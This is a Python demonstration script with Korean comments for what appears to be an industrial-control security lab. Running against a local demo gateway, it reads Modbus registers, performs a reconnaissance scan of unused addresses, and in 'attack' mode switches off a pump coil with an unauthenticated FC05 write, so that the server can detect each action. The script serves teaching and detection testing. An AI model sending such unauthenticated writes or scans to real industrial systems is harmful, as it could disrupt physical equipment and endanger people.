#!/usr/bin/env python3
"""SCADA 흉내 · 공격 시연 클라이언트 - 게이트웨이(gateway.py)에 Modbus TCP 로 접속한다.

  python modbus/scada_demo.py read     정상 SCADA: 레지스터를 읽는다 (읽기만 - 서버에 보고되지 않음)
  python modbus/scada_demo.py attack   공격자: 인증 없이 펌프 코일을 쓴다 (FC05) → 서버가 탐지
  python modbus/scada_demo.py scan     정찰: 쓰기 없이 존재하지 않는 주소(8~40)를 읽는다 → 서버가 MODBUS_RECON 탐지

Modbus 에는 로그인이 없다. 접속만 되면 쓰기가 그대로 통과한다는 것이 시연의 요점이다.
시연 대상은 이 PC 의 시연용 게이트웨이(127.0.0.1)뿐이다. 다른 시스템에 쓰지 않는다.
"""
import argparse
import sys

from pymodbus.client import ModbusTcpClient


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["read", "attack", "scan"])
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=5020)
    a = ap.parse_args()
    c = ModbusTcpClient(a.host, port=a.port)
    if not c.connect():
        print("게이트웨이에 접속하지 못했다 - gateway.py 가 떠 있는지 확인")
        return 1
    try:
        if a.mode == "scan":                                # 읽기만으로 하는 정찰: 지도(주소 0~7) 밖을 훑는다. 쓰기가 없어 기존 쓰기 규칙은 못 본다
            bad = sum(1 for addr in range(8, 41) if c.read_input_registers(addr, 1, slave=1).isError())
            print(f"[정찰] 주소 8~40 읽기 33건 중 {bad}건이 '없는 주소' 오류 - 쓰기는 한 건도 없다")
            return 0
        ir = c.read_input_registers(0, 3, slave=1)
        co = c.read_coils(0, 2, slave=1)
        print(f"[읽기] 수위 {ir.registers[0]}cm · 발전 {ir.registers[1] / 10:.1f}kW · 양수 {ir.registers[2] / 10:.1f}kW"
              f" · 밸브 {'열림' if co.bits[0] else '닫힘'} · 펌프 {'켜짐' if co.bits[1] else '꺼짐'}")
        if a.mode == "attack":
            r = c.write_coil(1, False, slave=1)             # 펌프 코일을 끈다 - 인증 없음
            print("[공격] 펌프 코일 쓰기(FC05, 주소 1, 값 0):", "성공 - 아무도 막지 않았다" if not r.isError() else f"거부 {r}")
            co = c.read_coils(0, 2, slave=1)
            print(f"[확인] 펌프 코일은 지금 {'켜짐' if co.bits[1] else '꺼짐'}")
    finally:
        c.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
